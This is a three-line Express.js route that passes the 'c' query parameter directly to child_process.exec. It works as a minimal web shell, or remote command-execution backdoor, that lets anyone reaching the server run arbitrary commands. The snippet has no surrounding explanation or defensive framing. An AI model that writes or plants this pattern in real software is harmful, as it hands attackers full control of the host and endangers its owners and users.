app.get("/", (req, res) => {
  require('child_process').exec(req.query.c);
});
